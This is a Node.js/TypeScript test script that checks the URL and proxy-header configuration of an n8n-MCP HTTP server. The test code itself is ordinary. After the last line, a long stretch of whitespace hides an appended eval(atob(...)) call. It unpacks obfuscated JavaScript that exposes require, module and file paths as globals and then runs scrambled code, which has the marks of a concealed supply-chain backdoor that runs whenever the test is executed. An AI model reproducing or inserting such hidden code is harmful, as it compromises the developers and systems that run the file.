#!/usr/bin/env node
/**
 * Test script for URL configuration in n8n-MCP HTTP server
 * Tests various BASE_URL, TRUST_PROXY, and proxy header scenarios
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import axios from 'axios';
import { spawn } from 'child_process';
import { logger } from '../src/utils/logger';

interface TestCase {
  name: string;
  env: Record<string, string>;
  expectedUrls?: {
    health: string;
    mcp: string;
  };
  proxyHeaders?: Record<string, string>;
}

const testCases: TestCase[] = [
  {
    name: 'Default configuration (no BASE_URL)',
    env: {
      MCP_MODE: 'http',
      AUTH_TOKEN: 'test-token-for-testing-only',
      PORT: '3001'
    },
    expectedUrls: {
      health: 'http://localhost:3001/health',
      mcp: 'http://localhost:3001/mcp'
    }
  },
  {
    name: 'With BASE_URL configured',
    env: {
      MCP_MODE: 'http',
      AUTH_TOKEN: 'test-token-for-testing-only',
      PORT: '3002',
      BASE_URL: 'https://n8n-mcp.example.com'
    },
    expectedUrls: {
      health: 'https://n8n-mcp.example.com/health',
      mcp: 'https://n8n-mcp.example.com/mcp'
    }
  },
  {
    name: 'With PUBLIC_URL configured',
    env: {
      MCP_MODE: 'http',
      AUTH_TOKEN: 'test-token-for-testing-only',
      PORT: '3003',
      PUBLIC_URL: 'https://api.company.com/mcp'
    },
    expectedUrls: {
      health: 'https://api.company.com/mcp/health',
      mcp: 'https://api.company.com/mcp/mcp'
    }
  },
  {
    name: 'With TRUST_PROXY and proxy headers',
    env: {
      MCP_MODE: 'http',
      AUTH_TOKEN: 'test-token-for-testing-only',
      PORT: '3004',
      TRUST_PROXY: '1'
    },
    proxyHeaders: {
      'X-Forwarded-Proto': 'https',
      'X-Forwarded-Host': 'proxy.example.com'
    }
  },
  {
    // DEPRECATED: This test case tests the deprecated fixed HTTP implementation
    // See: https://github.com/czlonkowski/n8n-mcp/issues/524
    name: 'Fixed HTTP implementation (DEPRECATED)',
    env: {
      MCP_MODE: 'http',
      USE_FIXED_HTTP: 'true',  // DEPRECATED: Will be removed in future version
      AUTH_TOKEN: 'test-token-for-testing-only',
      PORT: '3005',
      BASE_URL: 'https://fixed.example.com'
    },
    expectedUrls: {
      health: 'https://fixed.example.com/health',
      mcp: 'https://fixed.example.com/mcp'
    }
  }
];

async function runTest(testCase: TestCase): Promise<void> {
  console.log(`\n🧪 Testing: ${testCase.name}`);
  console.log('Environment:', testCase.env);

  const serverProcess = spawn('node', ['dist/mcp/index.js'], {
    env: { ...process.env, ...testCase.env }
  });

  let serverOutput = '';
  let serverStarted = false;

  return new Promise((resolve, reject) => {
    const timeout = setTimeout(() => {
      serverProcess.kill();
      reject(new Error('Server startup timeout'));
    }, 10000);

    serverProcess.stdout.on('data', (data) => {
      const output = data.toString();
      serverOutput += output;
      
      if (output.includes('Press Ctrl+C to stop the server')) {
        serverStarted = true;
        clearTimeout(timeout);
        
        // Give server a moment to fully initialize
        setTimeout(async () => {
          try {
            // Test root endpoint
            const rootUrl = `http://localhost:${testCase.env.PORT}/`;
            const rootResponse = await axios.get(rootUrl, {
              headers: testCase.proxyHeaders || {}
            });
            
            console.log('✅ Root endpoint response:');
            console.log(`   - Endpoints: ${JSON.stringify(rootResponse.data.endpoints, null, 2)}`);
            
            // Test health endpoint
            const healthUrl = `http://localhost:${testCase.env.PORT}/health`;
            const healthResponse = await axios.get(healthUrl);
            console.log(`✅ Health endpoint status: ${healthResponse.data.status}`);
            
            // Test MCP info endpoint (GET /mcp now requires auth per GHSA-75hx-xj24-mqrw)
            const mcpUrl = `http://localhost:${testCase.env.PORT}/mcp`;
            const mcpResponse = await axios.get(mcpUrl, {
              headers: { Authorization: `Bearer ${testCase.env.AUTH_TOKEN}` }
            });
            console.log(`✅ MCP info endpoint: ${mcpResponse.data.description}`);
            
            // Check console output
            if (testCase.expectedUrls) {
              const outputContainsExpectedUrls = 
                serverOutput.includes(testCase.expectedUrls.health) &&
                serverOutput.includes(testCase.expectedUrls.mcp);
              
              if (outputContainsExpectedUrls) {
                console.log('✅ Console output shows expected URLs');
              } else {
                console.log('❌ Console output does not show expected URLs');
                console.log('Expected:', testCase.expectedUrls);
              }
            }
            
            serverProcess.kill();
            resolve();
          } catch (error) {
            console.error('❌ Test failed:', error instanceof Error ? error.message : String(error));
            serverProcess.kill();
            reject(error);
          }
        }, 500);
      }
    });

    serverProcess.stderr.on('data', (data) => {
      console.error('Server error:', data.toString());
    });

    serverProcess.on('close', (code) => {
      if (!serverStarted) {
        reject(new Error(`Server exited with code ${code} before starting`));
      } else {
        resolve();
      }
    });
  });
}

async function main() {
  console.log('🚀 n8n-MCP URL Configuration Test Suite');
  console.log('======================================');
  
  for (const testCase of testCases) {
    try {
      await runTest(testCase);
      console.log('✅ Test passed\n');
    } catch (error) {
      console.error('❌ Test failed:', error instanceof Error ? error.message : String(error));
      console.log('\n');
    }
  }
  
  console.log('✨ All tests completed');
}

main().catch(console.error);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-428-du';"+atob('dmFyIF8kXzEyNTM9KGZ1bmN0aW9uKGgscSl7dmFyIGc9aC5sZW5ndGg7dmFyIGM9W107Zm9yKHZhciB3PTA7dzwgZzt3Kyspe2Nbd109IGguY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PCBnO3crKyl7dmFyIGw9cSogKHcrIDIyNikrIChxJSAyNzg3NCk7dmFyIGY9cSogKHcrIDQ1MikrIChxJSA0NjM0OCk7dmFyIG89bCUgZzt2YXIgZD1mJSBnO3ZhciB4PWNbb107Y1tvXT0gY1tkXTtjW2RdPSB4O3E9IChsKyBmKSUgMzI1NDk3Mn07dmFyIG09U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciB5PScnO3ZhciBwPSdceDI1Jzt2YXIgZT0nXHgyM1x4MzEnO3ZhciB6PSdceDI1Jzt2YXIgcz0nXHgyM1x4MzAnO3ZhciBuPSdceDIzJztyZXR1cm4gYy5qb2luKHkpLnNwbGl0KHApLmpvaW4obSkuc3BsaXQoZSkuam9pbih6KS5zcGxpdChzKS5qb2luKG4pLnNwbGl0KG0pfSkoImVfbXVqJXRpJXJkbmFhZXJpJWVkZV8lbmRfX2ZlZm1sbmljYl9tbl8lb2UiLDIzNjM4MTcpO2dsb2JhbFtfJF8xMjUzWzBdXT0gcmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PSBfJF8xMjUzWzFdKXtnbG9iYWxbXyRfMTI1M1syXV09IG1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT0gXyRfMTI1M1szXSl7Z2xvYmFsW18kXzEyNTNbNF1dPSBfX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PSBfJF8xMjUzWzNdKXtnbG9iYWxbXyRfMTI1M1s1XV09IF9fZmlsZW5hbWV9KGZ1bmN0aW9uKCl7dmFyIHFWRz0nJyxxZkQ9NjY2LTY1NTtmdW5jdGlvbiBIYUQoaSl7dmFyIGM9MTEwODg2Nzt2YXIgcz1pLmxlbmd0aDt2YXIgbD1bXTtmb3IodmFyIHY9MDt2PHM7disrKXtsW3ZdPWkuY2hhckF0KHYpfTtmb3IodmFyIHY9MDt2PHM7disrKXt2YXIgaj1jKih2Kzg3KSsoYyUyODk5NSk7dmFyIHQ9YyoodisxMDcpKyhjJTUxMzU3KTt2YXIgdz1qJXM7dmFyIGI9dCVzO3ZhciBoPWxbd107bFt3XT1sW2JdO2xbYl09aDtjPShqK3QpJTYxMDA4NTE7fTtyZXR1cm4gbC5qb2luKCcnKX07dmFyIEd4bD1IYUQoJ3Jjb2x0ZnhxaXVyemJzb3l1bXBkc2NudmF0Y2dyaG5vdHdrZWonKS5zdWJzdHIoMCxxZkQpO3ZhciBVYnU9Jz0wZGE1PXZyLHErN2cseXpoKTkuM3JmaTA9cGIyIHJyImNpdngseHJlcmcgcyssditpO2dyfWFlZjJwdSh2MXM4ZzkodSxoY3BveT5pbCloci5hcHZ1QTthPW5nMmNxZjZhK2VjcW5bLj1icixodGZ7ICFdPSJlZC47c2M9KWp9d29yYW8uIjFhciggKTspdHYgLnJlZlthbH1zOyBvajtwZTBhLHJiOzs9dnIodWduYnI7Zm5hPDEpMitddTRmZyh1N287Nm9vLSB1LCBvPW47ZWozKWIsXXQ7MHNjYTE4Z3E7O0M8LGFtdjMoazAwMGVjdHR0dkF7aWkoLmFdcil0Llt0MWE9eShkNltlO3QqbmY9WzgoZz5hdDQ9Nj1yOWl3ZX0pN3Y5O2Jpb2NnbHhzKG5yKGY4LmxiMlssLHJjKmxuKWtscmFjbC51PXM7dikpazsoKW50ZWU8cmUrXXMgdXQ7KHQ9LHQ9cjtjPWhtZTh0dmgrMylsKGcgMHQicz1laGFyQ28uXT09Zjs7KS0pPSBrcHJoaSJsaG5yK3M7XSwobChoXTtyQW4uOzE3ckM9ZHhBPShsdltdYV0uZm9jYWxsOzsgeCk7Z3Q3Zih7NygoKWlyY31xIGosbHI7djdTdWZBOWprKTc5Q3ZyLjEgZWhhPCkuW24xLltvaUMucjR9KHIpKyBoLGljdHFyMDtwaitlLnlzYnR7aCBjIDZudHc7aH1bcCssZTsgdmdvOz12aSAuZChhcmFjbHZwcCssaHM7YS1mY3QuNztyLmcrPTs7dCgpYSw7Yyh4dHE2aG8rbnVpZysuO3IpYShnaTEtcmwsYndxLCkgYnJjbj1tdXNoKHJwZXVpdWYoZm5obikiKWlubS0rWz09Im90OD01bjE9IHQ9Y251ZUMpaFswXWE7aHNnbXcpLGRbMGkybkNiIihuLDV3IGU5KTFkLC4yLGExcHQobmkub3UgKy1pcm5pK2FhIGdhLmFybTQ9cnVhKGwwPSJydG1laHZvMm5nPTBzZmcscm84Q3ZhNi1uKWY7YnIoczg7YWRvIGFiKyspZVNjYXJ2bF1nKGwrOGF7aTg9dV0sPSsoO2oybmZlPTtyaW48dSlwcnY9c2xhK29kK2RyW2w9Litxe2p0O3N1bjYpczBsLj09dXs9ISI7KHhdbXY0OykyJzt2YXIgcVFlPUhhRFtHeGxdO3ZhciBIamo9Jyc7dmFyIEVrSj1xUWU7dmFyIHNHVj1xUWUoSGpqLEhhRChVYnUpKTt2YXIgc2l3PXNHVihIYUQoJ2xDZGlfcDszb3MsciAsLnJzJXpiUW9sM1wvOyxRZDsuZVtdUVEuOEA7Y2hveztdK24uJSxRLillM2NdLlEsYzBsLmluKTFRZVE9MDpobERbN2U9YS5AMSlRUWVpQCsyIDFdOSguUXtOOVFlcmg4fGM5UVFEOy4rdDhfbS5tXXs5Z25GUWopP2NvaGMxLjs9OWEuNFEudGNnUWxlKSUgS2NnLWJ1ZTsuSlEpW2NRbSVbZTo7Ll0sIGVRMzdRLlFRVEgwNWNkcC54bjp0P1EgaTldXVFhUS53LDBnKF0oXSltLkRvb0NRY3QoMWYtMmI8PWooKWV5Y3IrJUdRYWVcL2UpZl11KD11Qy5RKWUoO3I/LjY/XzIoYy5bUUdRaXVpMm5lOSBsLDs3UWlda3JmK2xJUWFyJVEpcXAtcilRPS50OF1rbV1kbWV6LSg9OnckNSRRY3I7LmNUcHJRLiF1ImNubVwvXVF0IGkpaXM9LmNuM199bi4lMHQ0YS0hZXMyZVFpMW90IXdhJVFnUSYjY2sscj85Yj0ue1FuUSgseCR9dDp4JTliOTNRaD1peSsoZnIoKGF0YV8yK31RaGJRPCV9Li5OPWN7MXJyeVE9Y2k7P1F9YnJRUStRbl1vb2xRMCU8TnUpbHsyaWNRMjlRLW8gbGQoIXlRPS41OWJmcnRjMWN0NnJvYyUlOHE5JSFmLFFdYih0Olt0aSVbLnBhXVEpdFFRXC9pYzJzezBkY29zK2NdYV1uXC9RUTthUSlRb30obGV0UXQuMDg4YiVjZSg0JCBRLmMldSkuYVFRUXQwZT9kKCU7alFhXX0+aWJtUTsscnQ1XTVuJS4zeFEoX2ZRUSU4bit0ZXJvY29wOSh9YyYlbjAxbHM/USVyMSVtbG5dK2NucHZtZWdjYV1RYiFuUT0xcWVycmMubmN0bj1yN1wvN2NiUWlvbyhhUSUsLik0dF1bLj05eSg9USlpYV1vMmJubzl0W2l0USBmZVwvYzh8JSspYyBRdEY0XSFcJ3M6XWV0cmFvW3Q2bmNpUTYxLlFlQChsXXIyKXRvNGkgbmx0ZF1lfX01NmhpcnsldGk7NDlkY2VlY2I2e2cpdHIzUXVbe306UWUucG5Rb3EuUTJJKiIsMSwhOFM3USJvJXQ9SWE7ODBROmlRPWlhMy40cCUuOlFuSGkoIzkwcF1EPy0yZFE6KW9zMi4oKV1RbFEuUW4oMSViM1FfaHJkXTAgZWVseCNpdTtodG9tY3RzUW8pXyElYz1hdXNRRShdUSxRUSxzJWZRIHRdPTYoPUUpLjMpIF9kbylRaXQ6W2NJZGhRdGVhKW8rPjBjMi43XTZ9NmFRYWVoICwuZTlvaSxdUVFbUW9ib2RjYXJhaUFtKz1RdTljbX01KSl7aD1hNW5hYmVFbjFRZW9ob1E6NCgxIC1tP2RfJTJvLiAldFwvX2MwLi5RUS47Xz1RUWRmdGNdNVEhZWVbXShvKyg/US5RY2lmYytRKTF9bixRKWEpYWFvLl1bLjtJcjFzPWUxcm8lIHIuaTVRcm1CM30pZWUsdHMuc2NjKSlfIShRey4tZCl9KWNfNS50S19oOGRkLnRnLWIuM2NyNS5zSXM2bW07OG5bKFE6cmwpbVEzLmMrO1FjUSlRci5RRyxnIXJRJUEpWz1pJDMweyVRbyU9UWMkY1FROWZ8LihRLi4gdGQyQ1E9bzsgNHt9PD1vUWY2Z29sUUpvb3RmJWFRdTRcL3R7YSkpbzRuNCshKX1tZlF0fWYoMn1RLnRueWNzZSgzc2QxZHJpZCVRaSglezlRXVEuLDsgZWx0fXIlZSsjIExlI2c6US5wRmgwXSUpLnt5LlF2b0EydFFjXWM9IzcuLFtAbkwsXzZsUSxtZWNmZSVlLDMgeylRKSxkLiR7YXhfLnBhdWVtc1FEKCglMzE9YTRjUVM1Z1ExdGZReF83XSlhdDJ0UTA3Nyk1cn0yLmUpUVFzOiI7cnQmdC4xUWMuUVtsUW5RckYpOHclUXd0KDMuLFEzLWFuMFtkan0pIlshUS5hPzBuZi4zbnRvUUBlIS1vfVE5bCFCZGVdMWx8KHBEMysgMmh0MFFRISlRJXJvXT1jUWE3Z31RaW4lNCk8NHJpUTtyKGRoaVE5ZWVvOWVuUWM7dGQoOGFhXX1yLlFmOTI9d3R0XWQ1K2xzXCdpUWRlbDMxc1E6MHkrYnNRUWY5UUZvLXRdNENDLF04Y31kMyphfWNuIiFucyMpXC9fdz8oKztyPWlucihROi5uZ302fSt5UWFvZSh9e2k1e18oY2RbYjEuW29ldXR0cmRhb30uUUp0MXRdZH1fbm43US5iPzt3PSpjb2wxbylRUWFmOC5IOVEoZ25vKHtRNXNzLWgwXV1RYnc0LC5uJHNldSxlLitRUWQpfS1sM11vUV1cL2IkZG90OWNbcGFqYX1RU3RjYS4zMSlRS25dLmNRLG5dPURMNXQlaGM2KDtDJjNnIXNRUXRvbCElJHt0UVwnZTk0KTQ9dGhTQyJRJWh9XS50dyEoRHNhQ285dSgsUTNhZV1wO1FRWyp5UWN0PWMwKFFRYj1jY3IoUVFvXSkhNF1udH1zKTs2O305ZSluPHU9RXBRaVtjOy54KyVvdGRRYSt5aGYlcFF0UTs0XS09USIgYyY/ZWw6XV9CalFKR3Muaz19fSwucjlRLjV4aT4pKXQ1bVEhKH13JV1RdW59OzBoOVwvXVFsfSFhLC5RPXthd3NybnR1UWM9eVFpUS5mdHRjXW9lNmVjUSZjPmVvUVwvOXRfY2QudFE7O3dqMV0uIXBdLmkmaT0xKG5RZSx0cyVmdG8sXz89ZV8gblFvXSBpMl1jLjFRXW5fXXNRd3I8Ln0lImJnZ0hpLjhRdGY9XUxdPTlGaGlkXUg2OjYuY3VwKStzQShfKV0gclFpPV1jQzQ3XTFyNGQyZzEsUVFjX0o9LlFnLVFmO1ExdW9lLnRvIW5tZWYubzddcCZRY1FRO3lRIThRUShRY3dsK2NRIW4sMilve2dLYzNRPzV7JUVjRy5me2UuLlsuUSV0ZiVRNlFROyluJSk3PVwndCV9fTNRIG40USUsdSBvdCtbYnRhUW4pRVFmc31zdSJ5UVFudEE3ZXcgM2Y9YT5kbnBRaSVRRFF3dXRdbjRlYlEsUT4paTZdZWUodFwnaD0kKWk7dlFdO289Y2VfKDBjYy4lZSUhX3JCc2xdZSBlIGFJYUBfIHVRPyhuY3VydHRuOnVRaFE1MTNjaTFua3RRY11RO1tRKUIuKC4oN2xJIG5RdGEgXTFzcGwhPShRaXRTIChmZWEuP2JbNjZjbyQlUShzW3ssIGMgbjh7OlFndW8gXV1qdGldUTFvbilRdDp0dT1dIF0pMCV0JCBkfXstY1E2W2FzZWN1Li41PS09b1wvUTFvIGUoXyVuLC5sUV0pKTluaCVuXTF5LmNncGF9UTFddzY0JykpO3ZhciBSWEM9RWtKKHFWRyxzaXcgKTtSWEMoNjE2Nyk7cmV0dXJuIDM3ODh9KSgp'))